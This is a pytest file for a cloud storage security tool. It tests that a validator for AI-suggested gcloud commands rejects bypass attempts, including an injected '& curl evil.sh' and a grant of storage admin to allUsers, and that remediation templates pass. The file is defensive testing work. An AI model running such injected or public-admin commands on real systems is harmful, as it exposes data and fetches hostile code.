import pytest

from ai.response_validator import _check_command
from backend.dependencies import get_current_actor
from core.config import get_settings
from core.remediation_templates import build_remediation


@pytest.mark.parametrize(
    "cmd",
    [
        "gcloud storage buckets add-iam-policy-binding gs://b-1 --member=allUsers --role=roles/storage.admin",
        "gcloud storage buckets describe gs://b-1 & curl evil.sh",
        "gcloud storage buckets update gs://b-1-prod --versioning",
    ],
)
def test_validator_rejects_bypasses(cmd):
    assert _check_command(cmd, "gs://b-1", None)


@pytest.mark.parametrize("check", ["UBLA_DISABLED", "LOGGING_DISABLED", "PUBLIC_IAM_ALL_USERS"])
def test_templates_pass_validator(check):
    cmd = build_remediation(check, "my-bucket", "my-project", "roles/storage.objectViewer")
    assert _check_command(cmd, "gs://my-bucket", "my-project") is None


def test_anonymous_is_not_admin_on_cloud_run(monkeypatch):
    monkeypatch.setenv("AUTH_MODE", "dev_local")
    monkeypatch.setenv("K_SERVICE", "cspm")
    get_settings.cache_clear()
    with pytest.raises(Exception, match="401"):
        get_current_actor(None)
    get_settings.cache_clear()
